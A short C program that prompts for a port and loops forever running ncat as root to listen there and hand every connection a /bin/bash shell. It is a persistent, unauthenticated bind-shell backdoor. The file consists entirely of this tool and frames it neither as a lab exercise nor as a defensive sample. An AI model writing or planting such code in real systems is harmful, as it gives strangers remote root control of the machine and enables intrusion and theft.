#include<stdio.h>
#include<stdlib.h>
#include<string.h>

int main(){
	char portNumber[6];
	system("clear");
	system("echo 'Choose a port to listen on (e.g., 666):'");
	scanf("%5s", portNumber);
	char cmd[64];
	snprintf(cmd, sizeof(cmd), "sudo ncat -lp %s -e /bin/bash", portNumber);
	printf("Listening on port %s...\n", portNumber);
	while(true){
		system(cmd);
		printf("Connection closed. Listening again...\n");
		system("sleep 1");
		system("clear");
		printf("Listening on port %s...\n", portNumber);
	}

	return 0;
}
